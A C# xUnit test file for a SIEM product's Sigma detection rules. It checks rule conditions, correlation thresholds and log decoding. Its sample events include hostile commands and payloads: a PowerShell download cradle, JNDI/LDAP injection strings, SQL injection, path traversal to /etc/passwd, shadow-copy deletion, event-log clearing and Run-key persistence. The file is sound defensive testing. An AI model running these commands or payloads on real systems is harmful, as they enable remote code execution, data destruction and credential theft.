// Throwaway, copied into the product's test project: every condition of every rule (cases.json), the counting rules, and what
// real sources look like after the product's own readers. Any new rule is picked up by cases.py.
using System.Reflection;
using System.Text.Json;
using Tum.Trust.Security.Core.Models.Logging;
using Tum.Log.Infrastructure.Decoders;
using Tum.Trust.Security.Infrastructure.Sigma;
using Tum.Log.Infrastructure.Decoders.Packs;
using Tum.Siem.Agent.Services;
using Tum.Siem.Domain.Configuration;
using Tum.Siem.Server.Controllers;
using Xunit;
using Xunit.Abstractions;

namespace Tum.Log.Tests;

public class AllRulesTests(ITestOutputHelper output)
{
    private static readonly string Root = Environment.GetEnvironmentVariable("PRODUCT")!;
    private static readonly string[] Files = Directory.GetFiles(Path.Combine(Root, "rules"), "*.yml", SearchOption.AllDirectories);

    private static SigmaRuleEngine Engine()
    {
        var e = new SigmaRuleEngine();
        e.RegisterRules(Files.Select(f => SigmaRuleParser.ParseYaml(File.ReadAllText(f))).ToList());
        return e;
    }

    private static string Id(string slug) => SigmaRuleParser.ParseYaml(File.ReadAllText(Files.Single(f => Path.GetFileNameWithoutExtension(f) == slug))).Id;

    private void Report(string what, int all, List<string> bad)
    {
        output.WriteLine($"RESULT {what}: {all - bad.Count} of {all} as expected");
        bad.ForEach(b => output.WriteLine("  WRONG " + b));
        Assert.True(bad.Count == 0, $"{what}: {bad.Count} wrong\n" + string.Join("\n", bad));
    }

    [Fact]
    public void Every_value_of_every_condition()
    {
        var bad = new List<string>(); int all = 0; var engine = Engine();
        foreach (var c in JsonDocument.Parse(File.ReadAllText(Environment.GetEnvironmentVariable("CASES")!)).RootElement.EnumerateArray())
        {
            var e = c.GetProperty("event"); string? S(string n) => e.TryGetProperty(n, out var v) ? v.GetString() : null;
            var attrs = e.GetProperty("attrs").EnumerateObject().ToDictionary(p => p.Name, p => p.Value.GetString()!, StringComparer.OrdinalIgnoreCase);
            var entry = new TumLogEntry { EventName = S("EventName")!, PayloadSanitized = S("PayloadSanitized")!, RequestPath = S("RequestPath"), Severity = S("Severity") ?? "Information", UserId = S("UserId"), ClientIp = S("ClientIp") ?? "203.0.113.7", Attributes = attrs };
            bool hit = engine.Evaluate(entry).Any(m => !m.IsCorrelation && m.RuleId == c.GetProperty("rule").GetString()); all++;
            if (hit != c.GetProperty("expect").GetBoolean()) bad.Add($"{c.GetProperty("slug").GetString()} | {(hit ? "matched, should not" : "did not match")} | {c.GetProperty("what").GetString()}");
        }
        Report("conditions", all, bad);
    }

    private static TumLogEntry Ev(string name, string text, int at, string ip, string? user, string? pid = null) => new()
    {
        EventName = name, PayloadSanitized = text, ClientIp = ip, UserId = user, ApplicationName = "app", TimestampUtc = new DateTimeOffset(2026, 12, 31, 8, 0, 0, TimeSpan.Zero).AddSeconds(at),
        Attributes = new(StringComparer.OrdinalIgnoreCase) { ["Hostname"] = "h1", ["ProcessId"] = pid ?? "1", ["client_address"] = ip }
    };

    [Fact]
    public void Counting_rules()
    {
        var bad = new List<string>(); int all = 0;
        void Check(string slug, string what, int expected, IEnumerable<TumLogEntry> events)
        {
            var engine = Engine(); string id = Id(slug); int n = events.Sum(e => engine.Evaluate(e).Count(m => m.IsCorrelation && m.RuleId == id)); all++;
            if (n != expected) bad.Add($"{slug} | {what} | fired {n}, expected {expected}");
        }
        IEnumerable<TumLogEntry> N(int n, int step, Func<int, TumLogEntry> f) => Enumerable.Range(0, n).Select(f);
        TumLogEntry Fail(int i, int step, string ip = "203.0.113.7", string u = "bob") => Ev("AUTH.FAILED", "invalid_credentials", i * step, ip, u);
        Check("brute_force_burst_correlation", "9 failures", 0, N(9, 1, i => Fail(i, 1)));
        Check("brute_force_burst_correlation", "10 failures", 1, N(10, 1, i => Fail(i, 1)));
        Check("brute_force_burst_correlation", "10 failures from 10 addresses", 0, N(10, 1, i => Fail(i, 1, $"203.0.113.{i}")));
        Check("brute_force_burst_correlation", "10 failures in 10 minutes", 0, N(10, 1, i => Fail(i, 66)));
        Check("password_spraying_correlation", "4 accounts", 0, N(4, 1, i => Fail(i, 1, u: "u" + i)));
        Check("password_spraying_correlation", "5 accounts", 1, N(5, 1, i => Fail(i, 1, u: "u" + i)));
        Check("password_spraying_correlation", "one account, 9 times", 0, N(9, 1, i => Fail(i, 1)));
        Check("password_spraying_correlation", "5 accounts in 20 minutes", 0, N(5, 1, i => Fail(i, 300, u: "u" + i)));
        Check("token_replay_correlation", "2 addresses", 0, N(2, 1, i => Ev("AUTH.TOKEN_USED", "t", i, $"203.0.113.{i}", "bob")));
        Check("token_replay_correlation", "3 addresses", 1, N(3, 1, i => Ev("AUTH.TOKEN_USED", "t", i, $"203.0.113.{i}", "bob")));
        Check("token_replay_correlation", "3 addresses, 3 persons", 0, N(3, 1, i => Ev("AUTH.TOKEN_USED", "t", i, $"203.0.113.{i}", "u" + i)));
        Check("waf_block_burst_correlation", "9 blocks", 0, N(9, 1, i => Ev("WAF.BLOCK", "b", i, "203.0.113.7", null)));
        Check("waf_block_burst_correlation", "10 blocks", 1, N(10, 1, i => Ev("WAF.BLOCK", "b", i, "203.0.113.7", null)));
        Check("java_exception_burst_corr", "9 exceptions", 0, N(9, 1, i => Ev("APP.EXCEPTION", "e", i, "203.0.113.7", null)));
        Check("java_exception_burst_corr", "10 exceptions", 1, N(10, 1, i => Ev("APP.EXCEPTION", "e", i, "203.0.113.7", null)));
        Check("java_exception_burst_corr", "10 exceptions of 10 processes", 0, N(10, 1, i => Ev("APP.EXCEPTION", "e", i, "203.0.113.7", null, i.ToString())));
        Report("counting rules", all, bad);
    }

    private static readonly LogDecoderPipeline Decoders = LogDecoderPipeline.CreateDefault(LoadPacks());
    private static DecoderPackStore LoadPacks()
    {
        var packs = new DecoderPackStore(DecoderPacksOptions.DefaultDirectory, AppContext.BaseDirectory); packs.Reload();
        return packs;
    }

    // What the server makes of an agent's event, by its own code.
    private static TumLogEntry FromAgent(string name, string message, string? path)
    {
        var map = typeof(AgentIngestController).GetMethod("MapToLogEntry", BindingFlags.NonPublic | BindingFlags.Static)!; var p = map.GetParameters();
        object Make(Type t, Dictionary<string, object?> v) => JsonSerializer.Deserialize(JsonSerializer.Serialize(v), t, new JsonSerializerOptions(JsonSerializerDefaults.Web))!;
        var ev = Make(p[0].ParameterType, new() { ["eventName"] = name, ["message"] = message, ["sourcePath"] = path });
        var ag = Make(p[1].ParameterType, new() { ["agentId"] = "a1", ["hostname"] = "pc1" });
        return (TumLogEntry)map.Invoke(null, [ev, ag, "agent:pc1", "10.0.0.5", Decoders])!;
    }

    private static TumLogEntry Journal(string unit, string ident, string message)
    {
        var (e, _) = SystemdJournaldReader.ParseJournalJsonLine(JsonSerializer.Serialize(new Dictionary<string, string> { ["__CURSOR"] = Guid.NewGuid().ToString(), ["_SYSTEMD_UNIT"] = unit, ["SYSLOG_IDENTIFIER"] = ident, ["PRIORITY"] = "6", ["MESSAGE"] = message }), true, []);   // as the agent calls it
        return FromAgent(e!.EventName, e.Message, e.SourcePath);
    }

    private static TumLogEntry Win(string channel, string provider, int id, params string[] kv)
    {
        string data = string.Concat(Enumerable.Range(0, kv.Length / 2).Select(i => $"<Data Name=\"{kv[2 * i]}\">{System.Security.SecurityElement.Escape(kv[2 * i + 1])}</Data>"));
        var (e, _) = WindowsEventLogReader.ParseEventXml($"<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><Provider Name=\"{provider}\"/><EventID>{id}</EventID><Level>0</Level><TimeCreated SystemTime=\"2026-12-31T08:00:00.000Z\"/><EventRecordID>{id}</EventRecordID><Channel>{channel}</Channel><Computer>pc1</Computer></System><EventData>{data}</EventData></Event>", channel);
        return FromAgent(e!.EventName, e.Message, e.SourcePath);
    }

    private const string Aud = "Microsoft-Windows-Security-Auditing", Sys = "Microsoft-Windows-Sysmon", SysCh = "Microsoft-Windows-Sysmon/Operational";
    private static TumLogEntry Proc(string image, string cmd, string parent = @"C:\Windows\explorer.exe") => Win("Security", Aud, 4688, "SubjectUserName", "bob", "NewProcessName", image, "ParentProcessName", parent, "CommandLine", cmd);
    private static TumLogEntry Raw(string line) => Decoders.DecodeToEntry(line);
    private static TumLogEntry File_(string line) => FromAgent("AGENT.LOG_LINE", line, "/var/log/x.log");
    private static string Web(string path) => $"203.0.113.7 - - [31/Dec/2026:08:00:00 +0000] \"GET {path} HTTP/1.1\" 200 512 \"-\" \"curl/8\"";

    [Fact]
    public void Real_sources_reach_their_rule()
    {
        var cases = new List<(string Slug, string Source, Func<TumLogEntry> Make)>
        {
            ("ssh_password_failure", "agent, Linux journal", () => Journal("ssh.service", "sshd", "Failed password for root from 203.0.113.7 port 5022 ssh2")),
            ("ssh_password_failure", "agent, log file", () => File_("Dec 31 08:00:00 web1 sshd[812]: Failed password for root from 203.0.113.7 port 5022 ssh2")),
            ("ssh_password_failure", "syslog", () => Raw("<38>Dec 31 08:00:00 web1 sshd[812]: Failed password for invalid user admin from 203.0.113.7 port 5022 ssh2")),
            ("service_auth_failure", "agent, Linux journal", () => Journal("dovecot.service", "dovecot", "imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<bob>, method=PLAIN, rip=203.0.113.7, lip=10.0.0.5, TLS")),
            ("service_auth_failure", "agent, log file", () => File_("Dec 31 08:00:00 mx1 dovecot: imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<bob>, method=PLAIN, rip=203.0.113.7, lip=10.0.0.5, TLS")),
            ("sudoers_unauthorized_modification", "agent, Linux journal", () => Journal("session-1.scope", "sudo", "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tee /etc/sudoers.d/x")),
            ("sudoers_unauthorized_modification", "agent, watched file", () => FromAgent("FIM.FILE_MODIFIED", "File modified: /etc/sudoers", "/etc/sudoers")),
            ("php_webroot_webshell_drop", "agent, watched folder on Linux", () => FromAgent("FIM.FILE_CREATED", "File created: /var/www/html/uploads/a.php", "/var/www/html/uploads/a.php")),
            ("php_webroot_webshell_drop", "agent, watched folder on Windows", () => FromAgent("FIM.FILE_CREATED", @"File created: C:\inetpub\wwwroot\uploads\a.php", @"C:\inetpub\wwwroot\uploads\a.php")),
            ("web_account_shell", "agent, audit log file", () => File_("type=SYSCALL msg=audit(1767168000.123:4711): arch=c000003e syscall=59 success=yes exit=0 items=2 ppid=812 pid=4321 auid=4294967295 uid=33 gid=33 euid=33 comm=\"sh\" exe=\"/usr/bin/dash\" key=(null)")),
            ("windows_logon_failure", "agent, Windows Security", () => Win("Security", Aud, 4625, "TargetUserName", "bob", "LogonType", "3", "IpAddress", "203.0.113.7", "Status", "0xc000006d")),
            ("windows_user_account_created", "agent, Windows Security", () => Win("Security", Aud, 4720, "TargetUserName", "eve", "SubjectUserName", "bob")),
            ("event_log_clearing", "agent, Windows Security", () => Win("Security", "Microsoft-Windows-Eventlog", 1102)),
            ("event_log_clearing", "agent, Windows process", () => Proc(@"C:\Windows\System32\wevtutil.exe", "\"C:\\Windows\\System32\\wevtutil.exe\" cl Security")),
            ("ad_kerberoasting_service_ticket", "agent, Windows Security", () => Win("Security", Aud, 4769, "TargetUserName", "bob@CORP", "ServiceName", "svc_sql", "TicketEncryptionType", "0x17")),
            ("vssadmin_shadow_copy_deletion", "agent, Windows process", () => Proc(@"C:\Windows\System32\vssadmin.exe", "\"C:\\Windows\\System32\\vssadmin.exe\" delete shadows /all /quiet")),
            ("domain_trust_discovery", "agent, Windows process", () => Proc(@"C:\Windows\System32\nltest.exe", "nltest /domain_trusts")),
            ("powershell_download_cradle", "agent, Windows process", () => Proc(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.9/a')")),
            ("psexec_remote_service_creation", "agent, Windows process", () => Proc(@"C:\Windows\PSEXESVC.exe", @"C:\Windows\PSEXESVC.exe")),
            ("office_spawning_command_shell", "agent, Windows process", () => Proc(@"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")),
            ("office_spawning_command_shell", "agent, Sysmon", () => Win(SysCh, Sys, 1, "Image", @"C:\Windows\System32\cmd.exe", "CommandLine", "cmd.exe /c whoami", "ParentImage", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE")),
            ("web_proc_shell_spawn", "agent, Windows process", () => Proc(@"C:\Windows\System32\cmd.exe", "cmd.exe /c whoami", @"C:\Windows\System32\inetsrv\w3wp.exe")),
            ("web_proc_shell_spawn", "agent, Sysmon", () => Win(SysCh, Sys, 1, "Image", @"C:\Windows\System32\cmd.exe", "CommandLine", "cmd.exe /c whoami", "ParentImage", @"C:\Windows\System32\inetsrv\w3wp.exe")),
            ("mimikatz_lsass_read", "agent, Sysmon", () => Win(SysCh, Sys, 10, "SourceImage", @"C:\Users\bob\m.exe", "TargetImage", @"C:\Windows\System32\lsass.exe", "GrantedAccess", "0x1010")),
            ("registry_run_keys_persistence", "agent, Sysmon", () => Win(SysCh, Sys, 13, "Image", @"C:\x.exe", "TargetObject", @"HKU\S-1-5\Software\Microsoft\Windows\CurrentVersion\Run\u", "Details", @"C:\x.exe")),
            ("registry_run_keys_persistence", "agent, Windows process", () => Proc(@"C:\Windows\System32\reg.exe", "reg add \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\" /v u /d c:\\x.exe")),
            ("web_sqli_union_detection", "web server log, agent", () => File_(Web("/i?id=1%27%20UNION%20SELECT%20pw%20FROM%20users--"))),
            ("web_sqli_union_detection", "web server log, plus signs", () => File_(Web("/i?id=1%27+UNION+SELECT+pw+FROM+users--"))),
            ("web_sqli_union_detection", "web server log, small letters", () => File_(Web("/i?id=1%27%20union%20select%20pw--"))),
            ("web_path_traversal", "web server log", () => File_(Web("/d?f=../../../etc/passwd"))),
            ("web_path_traversal", "web server log, encoded", () => File_(Web("/d?f=%2e%2e%2f%2e%2e%2fetc%2fpasswd"))),
            ("ai_agent_framework_exposed_code_exec", "web server log", () => File_(Web("/api/v1/validate/code"))),
            ("ai_agent_credential_exfiltration", "web server log", () => File_(Web("/.env"))),
            ("java_jvm_exploit_primitives", "web server log", () => File_(Web("/?x=${jndi:ldap://203.0.113.9/a}"))),
            ("java_jvm_exploit_primitives", "Java log", () => File_("2026-12-31 08:00:00.123  WARN 1234 --- [nio-8080-exec-3] c.e.Api : bad header ${jndi:ldap://203.0.113.9/a}")),
            ("java_application_exception", "Java log", () => File_("2026-12-31 08:00:01.456 ERROR 1234 --- [nio-8080-exec-4] c.e.Api : request failed java.lang.IllegalStateException: x")),
            ("php_error_in_upload_dir", "PHP log", () => File_("[31-Dec-2026 08:00:03 UTC] PHP Fatal error:  Uncaught Error: x in /var/www/html/uploads/a.php:3")),
            ("cef_leef_firewall_intrusion_block", "CEF over syslog", () => Raw("<134>Dec 31 08:00:00 fw1 CEF:0|Vendor|FW|1|100|Intrusion attempt|8|src=203.0.113.7 dst=10.0.0.5 act=block")),
            ("k8s_audit_privileged_exec_or_secret_access", "Kubernetes audit", () => Raw("{\"kind\":\"Event\",\"apiVersion\":\"audit.k8s.io/v1\",\"level\":\"Metadata\",\"auditID\":\"a\",\"stage\":\"ResponseComplete\",\"requestURI\":\"/api/v1/namespaces/default/pods/p/exec\",\"verb\":\"create\",\"user\":{\"username\":\"bob\"},\"sourceIPs\":[\"203.0.113.7\"],\"objectRef\":{\"resource\":\"pods\",\"namespace\":\"default\",\"name\":\"p\",\"subresource\":\"exec\"},\"responseStatus\":{\"code\":101}}")),
            ("dns_tunneling_c2", "dnsmasq", () => Raw("<30>Dec 31 08:00:00 r1 dnsmasq[1]: query[TXT] abc.tunnel.dns.example from 10.0.0.9")),
            ("file_renamed_with_extra_ending", "agent, watched file", () => FromAgent("FIM.FILE_RENAMED", "FIM detected file rename from '/srv/share/a.docx' to '/srv/share/a.docx.locked' (sha256=n/a).", "/srv/share/a.docx.locked")),
        };
        var bad = new List<string>(); var engine = Engine();
        foreach (var (slug, source, make) in cases)
        {
            try
            {
                var e = make(); var hits = engine.Evaluate(e).Select(m => m.RuleTitle).ToList(); string A(string n) => e.Attributes != null && e.Attributes.TryGetValue(n, out var v) ? v : "-";
                if (!engine.Evaluate(e).Any(m => m.RuleId == Id(slug))) bad.Add($"{slug} | {source} | event {e.EventName}, tags {A(TumLogAttributes.LogSourceProduct)}/{A(TumLogAttributes.LogSourceService)}/{A(TumLogAttributes.LogSourceCategory)}, matched instead: [{string.Join("; ", hits)}], text: {e.PayloadSanitized[..Math.Min(160, e.PayloadSanitized.Length)]}");
            }
            catch (Exception ex) { bad.Add($"{slug} | {source} | {ex.GetBaseException().GetType().Name}: {ex.GetBaseException().Message}"); }
        }
        Report("real sources", cases.Count, bad);
    }

    /// <summary>Every sample line of every supported log format (most captured from the real product): what it becomes and which rules see it.</summary>
    [Fact]
    public void Every_log_format_against_the_rules()
    {
        var risk = new Tum.Trust.Security.Infrastructure.Risk.DynamicRiskEngine(); var bad = new List<string>(); int all = 0;
        foreach (string file in Directory.GetFiles(Path.Combine(Root, "tests", "Tum.Log.Tests", "Fixtures", "DecoderPacks")).Order())
        {
            foreach (string line in File.ReadAllLines(file).Where(l => l.Length > 0 && l[0] != '#' && !l.Contains("\"_comment\"")))
            {
                all++; var e = Raw(line); var engine = Engine(); string A(string n) => e.Attributes != null && e.Attributes.TryGetValue(n, out var v) ? v : "";
                var one = engine.Evaluate(e); double score = risk.EvaluateRisk(e, one).Score;
                var burst = new HashSet<string>();
                for (int i = 1; i < 12; i++) { var n = Raw(line); n.TimestampUtc = e.TimestampUtc.AddSeconds(i); foreach (var m in engine.Evaluate(n).Where(m => m.IsCorrelation)) burst.Add(m.RuleTitle); }
                output.WriteLine($"FORMAT|{Path.GetFileName(file).Split('.')[0]}|{e.EventName}|{e.Severity}|{e.ClientIp}|{e.UserId}|{score:F0}|{string.Join("; ", one.Select(m => $"{m.RuleTitle} ({m.Level})"))}|{string.Join("; ", burst)}|{line[..Math.Min(150, line.Length)]}");
                bool named = e.ClientIp is not ("" or "0.0.0.0" or "-"); if (!named && e.EventName == "AUTH.FAILED") output.WriteLine("  NO ADDRESS " + line[..Math.Min(120, line.Length)]);
                if (e.EventName is "AUTH.FAILED" or "WAF.BLOCK" && (burst.Count == 0) == named) bad.Add($"{Path.GetFileName(file)} | {e.EventName} from [{e.ClientIp}] twelve times, burst alerts {burst.Count}: {line[..Math.Min(170, line.Length)]}");
            }
        }
        Report("failed sign-ins and WAF blocks of every format", all, bad);
    }

    /// <summary>Which rules fire on which file: the built-in rules and an outside set (OUTSIDE), over the logs in PICK (one event per line or &lt;Event&gt;).</summary>
    [Fact]
    public void Pick_outside_rules()
    {
        if (Environment.GetEnvironmentVariable("PICK") is not { Length: > 0 } dir) return;
        var engine = new SigmaRuleEngine(); var rules = new List<Tum.Trust.Security.Core.Models.Sigma.SigmaRule>(); var level = new Dictionary<string, string>(); var src = new Dictionary<string, Tum.Trust.Security.Core.Models.Sigma.SigmaLogSource>(); var kinds = new Dictionary<string, int>();
        foreach (string f in Files.Concat(Directory.GetFiles(Environment.GetEnvironmentVariable("OUTSIDE")!, "*.yml", SearchOption.AllDirectories)))
            try { foreach (var r in SigmaRuleParser.ParseYamlDocuments(Files.Contains(f) || !Fixed ? File.ReadAllText(f) : System.Text.RegularExpressions.Regex.Replace(File.ReadAllText(f), @"(?m)^(\s+(?:- )?)(CommandLine|User)(?=[|:])", "$1X$2"))) { if (level.TryAdd(r.Id, $"{r.Level}|{r.Title}|{(Files.Contains(f) ? "built-in" : Path.GetRelativePath(Environment.GetEnvironmentVariable("OUTSIDE")!, f).Replace('\\', '/'))}")) { rules.Add(r); src[r.Id] = r.LogSource; } } } catch (Exception e) { output.WriteLine($"PARSE {f} {e.Message[..Math.Min(80, e.Message.Length)]}"); }
        engine.RegisterRules(rules); using var w = new StreamWriter(Path.Combine(dir, "hits.tsv")); int n = 0;
        foreach (string f in Directory.GetFiles(dir, "*.*", SearchOption.AllDirectories).Where(f => f.EndsWith(".xml") || f.EndsWith(".log")).Order())
        {
            string text = File.ReadAllText(f); var lines = f.EndsWith(".xml") ? System.Text.RegularExpressions.Regex.Matches(text, "<Event[ >].*?</Event>", System.Text.RegularExpressions.RegexOptions.Singleline).Select(m => m.Value) : text.Split('\n').Where(l => l.Trim().Length > 0);
            var hits = new Dictionary<string, int>();
            foreach (string l in lines.Take(6000)) { n++; var e = Raw(l); var k = Label(e, l); if (Fixed) foreach (var (an, av) in new[] { (TumLogAttributes.LogSourceProduct, k.P), (TumLogAttributes.LogSourceService, k.S), (TumLogAttributes.LogSourceCategory, k.C) }) if (av is { } && k.P != null) e.Attributes![an] = av; else if (k.P != null) e.Attributes!.Remove(an); if (f.Contains("quiet")) { string kk = $"{k.P}/{k.S}/{k.C}"; kinds[kk] = kinds.GetValueOrDefault(kk) + 1; } foreach (var m in engine.Evaluate(e).Where(m => !m.IsCorrelation && (!Fixed || level[m.RuleId].EndsWith("built-in") || Fits(src[m.RuleId], k))).DistinctBy(m => m.RuleId)) hits[m.RuleId] = hits.GetValueOrDefault(m.RuleId) + 1; }
            w.WriteLine($"F\t{Path.GetRelativePath(dir, f).Replace('\\', '/')}"); foreach (var (id, c) in hits) w.WriteLine($"H\t{id}\t{c}\t{level.GetValueOrDefault(id, "?")}");
        }
        foreach (var (k, c) in kinds.OrderByDescending(x => x.Value).Take(40)) output.WriteLine($"KIND {c} {k}"); output.WriteLine($"PICKED {rules.Count} rules over {n} events");
    }

    // What the product would do after three fixes: the command line read on its own (not the whole message), the log source named the
    // way Sigma names it, and a rule for another kind of log never applied to an event of unknown or different kind.
    private static readonly bool Fixed = Environment.GetEnvironmentVariable("FIXED") == "1";

    private static bool Fits(Tum.Trust.Security.Core.Models.Sigma.SigmaLogSource r, (string? P, string? S, string? C) k)
    {
        static bool Same(string? rule, string? got) => string.IsNullOrEmpty(rule) || string.Equals(rule, got, StringComparison.OrdinalIgnoreCase);
        return Same(r.Product, k.P) && Same(r.Service, k.S) && (Same(r.Category, k.C) || (r.Category == "registry_event" && k.C?.StartsWith("registry_") == true) || (r.Category == "file_event" && k.C == "file_event"));
    }

    private static (string? P, string? S, string? C) Label(TumLogEntry e, string raw)
    {
        e.Attributes ??= new(StringComparer.OrdinalIgnoreCase);
        string? A(string n) => e.Attributes.TryGetValue(n, out var v) ? v : e.Attributes.FirstOrDefault(x => x.Key.Equals(n, StringComparison.OrdinalIgnoreCase)).Value;
        string? p = A(TumLogAttributes.LogSourceProduct), sv = A(TumLogAttributes.LogSourceService), c = A(TumLogAttributes.LogSourceCategory);
        if (!Fixed) return (p, sv, c);
        if (A("CommandLine") is { } cl) e.Attributes["XCommandLine"] = cl;
        if ((A("User") ?? e.UserId) is { } u) e.Attributes["XUser"] = u;
        if (c == "webserver")
        {
            string path = e.RequestPath ?? "", both = path + " " + Uri.UnescapeDataString(path.Replace('+', ' ')); int q = path.IndexOf('?');
            foreach (string n in new[] { "cs-uri-query", "cs-uri", "c-uri", "cs-uri-stem" }) e.Attributes[n] = n == "cs-uri-stem" ? (q < 0 ? path : path[..q]) : both;
            if (e.HttpMethod is { } m) e.Attributes["cs-method"] = m; if (e.StatusCode is { } st) e.Attributes["sc-status"] = st.ToString();
            if (A("user_agent") is { } ua) { e.Attributes["c-useragent"] = ua; e.Attributes["cs-user-agent"] = ua; } if (A("referer") is { } rf) e.Attributes["cs-referer"] = rf;
            return (null, null, c);
        }
        if (p != "windows") return (p, sv, c);
        string ch = (A("channel") ?? "").ToLowerInvariant(); int id = int.TryParse(A("EventID"), out int x) ? x : 0;
        if (sv == "sysmon") return (p, sv, id switch
        {
            1 => "process_creation", 2 => "file_change", 3 => "network_connection", 5 => "process_termination", 6 => "driver_load", 7 => "image_load", 8 => "create_remote_thread",
            9 => "raw_access_thread", 10 => "process_access", 11 => "file_event", 12 => A("EventType") == "CreateKey" ? "registry_add" : "registry_delete", 13 => "registry_set", 14 => "registry_rename",
            15 => "create_stream_hash", 17 or 18 => "pipe_created", 19 or 20 or 21 => "wmi_event", 22 => "dns_query", 23 or 26 => "file_delete", 25 => "process_tampering", 29 => "file_executable_detected", _ => "sysmon_other"
        });
        if (ch == "security") return (p, "security", id == 4688 ? "process_creation" : null);
        if (ch == "windows powershell") return (p, "powershell-classic", id == 400 ? "ps_classic_start" : id == 600 ? "ps_classic_provider_start" : null);
        if (ch == "microsoft-windows-powershell/operational") return (p, "powershell", id == 4104 ? "ps_script" : id == 4103 ? "ps_module" : null);
        foreach (var (part, name) in new[] { ("windows defender", "windefend"), ("taskscheduler", "taskscheduler"), ("bits-client", "bits-client"), ("wmi-activity", "wmi"), ("localsessionmanager", "terminalservices-localsessionmanager"),
            ("appxdeploymentserver", "appxdeployment-server"), ("firewall with advanced", "firewall-as"), ("codeintegrity", "codeintegrity-operational"), ("ntlm", "ntlm"), ("applocker", "applocker"), ("smbclient/security", "smbclient-security"), ("dns-server", "dns-server") })
            if (ch.Contains(part)) return (p, name, null);
        return (p, ch, null);
    }
}
